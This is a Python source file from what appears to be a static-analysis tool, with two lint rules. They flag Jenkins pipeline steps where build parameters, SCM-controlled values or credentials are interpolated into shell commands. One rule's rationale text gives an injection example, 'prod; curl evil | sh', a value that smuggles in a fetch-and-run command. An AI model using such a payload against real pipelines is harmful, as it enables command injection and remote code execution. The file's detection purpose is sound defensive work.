"""Groovy pack (SPEC 6.1, PLAN phase F): Jenkins pipeline interpolation.

Jenkins' own guidance on string interpolation: a double-quoted Groovy string
is interpolated by Groovy before the ``sh``, ``bat``, ``powershell`` or
``pwsh`` step hands it to a command interpreter, so a build parameter or an
SCM-controlled value becomes part of the command text (injection), and a
credential becomes part of the step's arguments, where it is visible to the
process table and the build record. A single-quoted script that lets the
shell expand an environment variable (``sh 'echo "$TAG"'``) is the safe form.

Every rule reads ``masked_code`` and statements: string and comment interiors
are blanked while the GString lexer keeps the code of ``$name``, ``$a.b`` and
``${...}`` interpolations visible, so a reference found in a step's script
argument is either interpolated by Groovy or concatenated into the command;
text that only mentions ``params`` in a single-quoted string or a comment is
never reported. Gradle build scripts (the ``manifest`` class) and test code
are not checked.
"""

from __future__ import annotations

import bisect
import dataclasses
import itertools
import re
from collections.abc import Iterator

from codeveto.rules.base import FileContext, Hit, rule
from codeveto.statements import Statement

_GROOVY = frozenset({"groovy"})
_SOURCE = frozenset({"source"})

# A shell step: ``sh "..."``, ``sh(...)``, ``sh script: "..."``, ``steps.sh(...)``.
_STEP = re.compile(
    r"(?<![\w$])(sh|bat|powershell|pwsh)"
    r"(?:\s{0,20}(\()|[ \t]{1,20}(?=[\"']|[A-Za-z_]\w{0,30}[ \t]{0,20}:))"
)
_DECLARED = re.compile(r"(?:\bdef|\bvoid|\bString|\bObject|\bstatic|\bprivate|\bpublic)\s{1,20}$")
_NAMED = re.compile(r"\s{0,200}([A-Za-z_]\w{0,60})\s{0,20}:(?!:)")

_PARAMS = re.compile(r"(?<![\w$.])params(?![\w$])")
_PARAMS_TAIL = re.compile(r"\s{0,20}\??\.\s{0,20}([A-Za-z_]\w{0,100})")
_ENV_REF = re.compile(r"(?<![\w$.])env\s{0,20}\??\.\s{0,20}([A-Za-z_]\w{0,100})")
_BARE = re.compile(r"(?<![\w$.])([A-Za-z_]\w{0,100})(?![\w$])(?!\s{0,20}[:(])")
_LOCAL_PARAMS = re.compile(
    r"(?:\bdef|\bMap|\bvar|\bfinal|\bObject|\bLinkedHashMap|\bHashMap)(?:<[^<>\n]{0,80}>)?"
    r"\s{1,20}params(?![\w$])"
)

# Parameter definitions: ``string(name: 'TAG', ...)``, ``booleanParam(name: ...)``.
_PARAM_DEF = re.compile(
    r"(?<![\w$.])(string|text|password|choice|booleanParam|gitParameter|extendedChoice|"
    r"stringParam|textParam|choiceParam|validatingString|base64File|stashedFile|file|run)"
    r"\s{0,20}\("
)
_NAME_ARG = re.compile(r"(?<![\w$])name\s{0,20}:\s{0,20}(['\"])")
_SAFE_PARAM_KINDS = frozenset({"booleanParam"})

# Environment values Jenkins and its SCM plugins fill from a branch, tag,
# pull request or commit: whoever pushes the change chooses them.
_UNTRUSTED_ENV = frozenset(
    {
        "BRANCH_NAME",
        "CHANGE_TITLE",
        "CHANGE_BRANCH",
        "CHANGE_FORK",
        "CHANGE_AUTHOR",
        "CHANGE_AUTHOR_DISPLAY_NAME",
        "CHANGE_AUTHOR_EMAIL",
        "TAG_NAME",
        "GIT_BRANCH",
        "GIT_LOCAL_BRANCH",
        "GIT_AUTHOR_NAME",
        "GIT_AUTHOR_EMAIL",
        "GIT_COMMITTER_NAME",
        "GIT_COMMITTER_EMAIL",
        "gitlabSourceBranch",
        "gitlabTargetBranch",
        "gitlabBranch",
        "gitlabMergeRequestTitle",
        "gitlabMergeRequestDescription",
        "gitlabUserName",
        "gitlabUserEmail",
        "gitlabSourceRepoName",
        "ghprbPullTitle",
        "ghprbPullDescription",
        "ghprbPullLongDescription",
        "ghprbSourceBranch",
        "ghprbPullAuthorLogin",
        "ghprbCommentBody",
        "ghprbActualCommitAuthor",
    }
)

_WITH_CREDENTIALS = re.compile(r"(?<![\w$.])withCredentials\s{0,20}\(")
_CRED_VAR = re.compile(r"(?<![\w$])([A-Za-z]\w{0,40})\s{0,20}:\s{0,20}(['\"])")
_ENV_CREDENTIAL = re.compile(
    r"^\s{0,200}([A-Za-z_]\w{0,100})\s{0,20}=\s{0,20}credentials\s{0,20}\("
)


def _touched(ctx: FileContext, stmt: Statement) -> bool:
    added = ctx.added_lines
    return any(n in added for n in range(stmt.start_line, stmt.end_line + 1))


def _close(masked: str, open_at: int, limit: int | None = None) -> int:
    """Offset of the bracket closing the one at ``open_at``, or ``limit`` when cut off."""
    end = len(masked) if limit is None else limit
    depth = 0
    for i in range(open_at, end):
        c = masked[i]
        if c in "([{":
            depth += 1
        elif c in ")]}":
            depth -= 1
            if depth == 0:
                return i
    return end


def _split_args(masked: str, lo: int, hi: int) -> list[tuple[int, int]]:
    """Top-level comma-separated parts of ``masked[lo:hi]``."""
    parts: list[tuple[int, int]] = []
    depth = 0
    start = lo
    for i in range(lo, hi):
        c = masked[i]
        if c in "([{":
            depth += 1
        elif c in ")]}":
            depth -= 1
        elif c == "," and depth == 0:
            parts.append((start, i))
            start = i + 1
    parts.append((start, hi))
    return parts


def _literal(ctx: FileContext, offset: int) -> str | None:
    """Content of the string literal whose opening quote is at file ``offset``."""
    spans = ctx.strings()
    starts = [s.start for s in spans]
    i = bisect.bisect_left(starts, offset)
    if i < len(spans) and spans[i].start == offset and not spans[i].interpolations:
        return (ctx.new_text or "")[spans[i].content_start : spans[i].content_end]
    return None


class _Step:
    """A shell step call and the range of its script argument (statement offsets)."""

    __slots__ = ("hi", "lo", "name", "start")

    def __init__(self, name: str, start: int, lo: int, hi: int) -> None:
        self.name = name
        self.start = start
        self.lo = lo
        self.hi = hi


def _steps(stmt: Statement) -> Iterator[_Step]:
    """Shell steps in ``stmt`` with their script argument."""
    masked = stmt.masked
    for m in _STEP.finditer(masked):
        if _DECLARED.search(masked[max(0, m.start() - 40) : m.start()]):
            continue
        if m.group(2):
            lo = m.end()
            hi = _close(masked, m.end() - 1)
        else:
            lo = m.end()
            hi = len(masked)
        script: tuple[int, int] | None = None
        for i, (a, b) in enumerate(_split_args(masked, lo, hi)):
            named = _NAMED.match(masked, a, b)
            if named is None:
                if i == 0:
                    script = (a, b)
                continue
            if named.group(1) == "script":
                script = (named.end(), b)
                break
        if script is not None:
            yield _Step(m.group(1), m.start(), script[0], script[1])


def _param_kinds(ctx: FileContext) -> dict[str, str]:
    """Parameters this file declares: name to definition kind (``string``, ``booleanParam``)."""
    kinds: dict[str, str] = {}
    for stmt in ctx.statements():
        masked = stmt.masked
        if "name" not in masked:
            continue
        for m in _PARAM_DEF.finditer(masked):
            hi = _close(masked, m.end() - 1)
            name = _NAME_ARG.search(masked, m.end(), hi)
            if name is None:
                continue
            value = _literal(ctx, stmt.start + name.start(1))
            if value and value.isidentifier():
                kinds.setdefault(value, m.group(1))
    return kinds


def _per_line(
    stmt: Statement, step: str, refs: Iterator[tuple[int, str, str | None]]
) -> Iterator[Hit]:
    """One hit per line: the strongest severity, every reference on the line as evidence."""
    lines: dict[int, tuple[int, list[str], str | None]] = {}
    for offset, ref, severity in sorted(refs, key=lambda r: r[0]):
        line = stmt.line_of(offset)
        if line not in lines:
            start = stmt.line_starts[bisect.bisect_right(stmt.line_starts, offset) - 1]
            lines[line] = (offset - start + 1, [ref], severity)
            continue
        column, found, strongest = lines[line]
        if ref not in found:
            found.append(ref)
        if severity is None:
            strongest = None
        lines[line] = (column, found, strongest)
    for line, (column, found, severity) in lines.items():
        evidence = f"{step}: {', '.join(found)}"
        yield Hit(line, column=column, evidence=evidence, severity=severity)


# --- groovy/jenkins-shell-interpolation ------------------------------------------------


def _shell_refs(
    stmt: Statement, step: _Step, params: dict[str, str], local_params: bool
) -> Iterator[tuple[int, str, str | None]]:
    """``(offset, reference, severity)`` of untrusted values in the step's script."""
    masked = stmt.masked
    for m in _PARAMS.finditer(masked, step.lo, step.hi):
        tail = _PARAMS_TAIL.match(masked, m.end(), step.hi)
        name = tail.group(1) if tail else None
        if name in ("get", "getAt", "containsKey"):
            name = None
        if name is not None and params.get(name) in _SAFE_PARAM_KINDS:
            continue
        ref = f"params.{name}" if name else "params"
        yield m.start(), ref, "warning" if local_params else None
    for m in _ENV_REF.finditer(masked, step.lo, step.hi):
        name = m.group(1)
        if name in params and params[name] not in _SAFE_PARAM_KINDS:
            yield m.start(), f"env.{name}", None
        elif name in _UNTRUSTED_ENV:
            yield m.start(), f"env.{name}", "warning"
    for m in _BARE.finditer(masked, step.lo, step.hi):
        name = m.group(1)
        if name in params and params[name] not in _SAFE_PARAM_KINDS:
            yield m.start(), name, None
        elif name in _UNTRUSTED_ENV:
            yield m.start(), name, "warning"


# A local assignment: ``def x = ...``, ``String x = ...``, ``final def x = ...``, ``x = ...``.
_ASSIGN = re.compile(
    r"\s{0,200}(?:(?:def|final|var|static|private|public|[A-Z][\w.]{0,60}(?:<[^<>\n]{0,80}>)?)"
    r"\s{1,20}){0,3}([A-Za-z_]\w{0,100})\s{0,20}=(?![=~])"
)
# A value that only tests the source (``params.X == 'prod'``) carries none of its text.
_TEST = re.compile(
    r"==|!=|=~|\.\s{0,20}(?:equals|equalsIgnoreCase|contains|startsWith|endsWith|matches|"
    r"isEmpty|toBoolean|toInteger|toLong|size|length)\s{0,20}\("
)
_MAX_HOPS = 4

# name -> (file offsets of its assignments, ``(source, severity, hops)`` or None for each).
_Taint = dict[str, tuple[list[int], list[tuple[str, str | None, int] | None]]]


def _taint_at(taint: _Taint, name: str, offset: int) -> tuple[str, str | None, int] | None:
    """What ``name`` holds at file ``offset``: its last assignment before it."""
    entry = taint.get(name)
    if entry is None:
        return None
    i = bisect.bisect_left(entry[0], offset) - 1
    return entry[1][i] if i >= 0 else None


def _in_call(masked: str, lo: int, hi: int) -> list[bool]:
    """For each offset of ``masked[lo:hi]``: inside the arguments of a call such as ``f(x)``.

    A helper's result (``flavor(env.BRANCH_NAME)``) is not the source's text, so a
    value passed to a call does not taint the local; grouping parentheses do.
    """
    out: list[bool] = []
    stack: list[bool] = []
    calls = 0
    for i in range(lo, hi):
        c = masked[i]
        if c == "(":
            j = i - 1
            while j >= lo and masked[j] in " \t":
                j -= 1
            call = j >= lo and (masked[j].isalnum() or masked[j] in "_$")
            stack.append(call)
            calls += call
        elif c == ")" and stack:
            calls -= stack.pop()
        out.append(calls > 0)
    return out


def _local_taint(ctx: FileContext, params: dict[str, str], local_params: bool) -> _Taint:
    """One pass over the file: locals assigned an untrusted value, chained up to 4 hops."""
    taint: _Taint = {}
    for stmt in ctx.statements():
        masked = stmt.masked
        m = _ASSIGN.match(masked)
        if m is None or m.group(1) in ("params", "env"):
            continue
        lo, hi = m.end(), len(masked)
        value: tuple[str, str | None, int] | None = None
        if not _TEST.search(masked, lo, hi) and not _STEP.search(masked, lo, hi):
            in_call = _in_call(masked, lo, hi)
            rhs = _Step("", 0, lo, hi)
            refs = [
                (ref, sev, 0)
                for at, ref, sev in _shell_refs(stmt, rhs, params, local_params)
                if not in_call[at - lo]
            ]
            for b in _BARE.finditer(masked, lo, hi):
                held = _taint_at(taint, b.group(1), stmt.start + b.start())
                if held is not None and held[2] < _MAX_HOPS and not in_call[b.start() - lo]:
                    refs.append(held)
            if refs:
                source, severity, hops = min(refs, key=lambda r: r[1] is not None)
                value = (source, severity, hops + 1)
        if value is None and m.group(1) not in taint:
            continue
        offsets, values = taint.setdefault(m.group(1), ([], []))
        offsets.append(stmt.start)
        values.append(value)
    return taint


def _tainted_refs(
    stmt: Statement, step: _Step, params: dict[str, str], taint: _Taint
) -> Iterator[tuple[int, str, str | None]]:
    """Tainted locals in the step's script, named with the value they came from."""
    for m in _BARE.finditer(stmt.masked, step.lo, step.hi):
        name = m.group(1)
        if name in params or name in _UNTRUSTED_ENV:
            continue
        held = _taint_at(taint, name, stmt.start + m.start())
        if held is not None:
            yield m.start(), f"{name} ({held[0]})", held[1]


@rule(
    id="groovy/jenkins-shell-interpolation",
    severity="error",
    title="Build parameter interpolated into a shell step",
    languages=_GROOVY,
    classes=_SOURCE,
    rationale=(
        "Groovy interpolates a double-quoted string before the sh, bat, powershell or "
        'pwsh step passes it to the command interpreter, so `sh "deploy ${params.TARGET}"` '
        "runs whatever text the person who started the build typed: `prod; curl evil | sh` "
        "is a valid string parameter. Jenkins' pipeline documentation calls this out as "
        "injection. A `params.*` value, or a parameter the pipeline declares used through "
        "`env` or by its bare name, is an error; a branch, tag, pull request title or "
        "commit author name from the SCM (`env.BRANCH_NAME`, `env.CHANGE_TITLE`) is a "
        "warning, since whoever pushes a branch chooses it. A local variable assigned one "
        "of these values earlier in the file (`def t = params.TARGET`, or a command string "
        "built from one) is reported where it reaches the step. Boolean parameters, build "
        "numbers and other Jenkins-controlled values are not reported."
    ),
    hint=(
        "Use a single-quoted script and let the shell expand the variable: "
        "sh 'deploy \"$TARGET\"' (parameters are environment variables), or withEnv."
    ),
    tags={"groovy", "jenkins", "security", "cwe-78"},
)
def jenkins_shell_interpolation(ctx: FileContext) -> Iterator[Hit]:
    """``params.*`` and SCM values in the script argument of a shell step."""
    params: dict[str, str] | None = None
    local_params: bool | None = None
    taint: _Taint = {}
    for stmt in ctx.statements():
        if not _touched(ctx, stmt):
            continue
        for step in _steps(stmt):
            if params is None:
                params = _param_kinds(ctx)
                local_params = any(
                    _LOCAL_PARAMS.search(s.masked) is not None for s in ctx.statements()
                )
                taint = _local_taint(ctx, params, local_params)
            refs = _shell_refs(stmt, step, params, bool(local_params))
            local = list(_tainted_refs(stmt, step, params, taint))
            via: dict[int, list[str]] = {}
            for offset, ref, _ in local:
                via.setdefault(stmt.line_of(offset), []).append(ref)
            for hit in _per_line(stmt, step.name, itertools.chain(refs, local)):
                if hit.line in via:
                    names = ", ".join(dict.fromkeys(via[hit.line]))
                    message = f"Untrusted value reaches the {step.name} step through {names}"
                    hit = dataclasses.replace(hit, message=message)
                yield hit


# --- groovy/jenkins-credential-interpolation -------------------------------------------


def _credential_scopes(ctx: FileContext) -> list[tuple[int, int, frozenset[str]]]:
    """``(start, end, names)``: credential variables and the file range they are bound in."""
    text_len = len(ctx.masked_code)
    masked_file = ctx.masked_code
    scopes: list[tuple[int, int, frozenset[str]]] = []
    env_names: set[str] = set()
    for stmt in ctx.statements():
        masked = stmt.masked
        env = _ENV_CREDENTIAL.match(masked)
        if env is not None:
            name = env.group(1)
            env_names.update((name, f"{name}_USR", f"{name}_PSW"))
        for m in _WITH_CREDENTIALS.finditer(masked):
            close = _close(masked, m.end() - 1)
            names: set[str] = set()
            for var in _CRED_VAR.finditer(masked, m.end(), close):
                key = var.group(1)
                if not key.endswith(("Variable", "variable")):
                    continue
                value = _literal(ctx, stmt.start + var.start(2))
                if value and value.isidentifier():
                    names.add(value)
            if not names:
                continue
            body = stmt.start + close + 1
            while body < text_len and masked_file[body] in " \t\r\n":
                body += 1
            if body < text_len and masked_file[body] == "{":
                scopes.append((body, _close(masked_file, body), frozenset(names)))
    if env_names:
        scopes.append((0, text_len, frozenset(env_names)))
    return scopes


_NAME_REF = re.compile(r"(?<![\w$.])(?:env\s{0,20}\??\.\s{0,20})?([A-Za-z_]\w{0,100})(?![\w$])")


@rule(
    id="groovy/jenkins-credential-interpolation",
    severity="error",
    title="Credential interpolated into a shell step",
    languages=_GROOVY,
    classes=_SOURCE,
    rationale=(
        "A variable bound by withCredentials (or by `credentials()` in an environment "
        "block) holds the secret itself. Interpolated into a double-quoted sh, bat, "
        "powershell or pwsh script, Groovy puts the secret into the command text: it is "
        "visible in the process table to every job on the agent, can end up in the build "
        "record, and shell metacharacters in it change the command. Jenkins warns about "
        'this pattern ("insecure interpolation of sensitive variables"). Referencing the '
        "variable in a single-quoted script lets the shell read it from the environment "
        "instead, which is the documented safe form."
    ),
    hint="Use a single-quoted script so the shell expands it: sh 'curl -u \"$USER:$TOKEN\" ...'.",
    tags={"groovy", "jenkins", "security", "secrets", "cwe-214"},
)
def jenkins_credential_interpolation(ctx: FileContext) -> Iterator[Hit]:
    """Credential variables referenced in the script argument of a shell step in scope."""
    scopes: list[tuple[int, int, frozenset[str]]] | None = None
    for stmt in ctx.statements():
        if not _touched(ctx, stmt):
            continue
        for step in _steps(stmt):
            if scopes is None:
                scopes = _credential_scopes(ctx)
            if not scopes:
                return
            at = stmt.start + step.start
            names: set[str] = set()
            for lo, hi, bound in scopes:
                if lo < at < hi:
                    names.update(bound)
            if not names:
                continue
            refs = (
                (m.start(), m.group(1), None)
                for m in _NAME_REF.finditer(stmt.masked, step.lo, step.hi)
                if m.group(1) in names
            )
            yield from _per_line(stmt, step.name, refs)
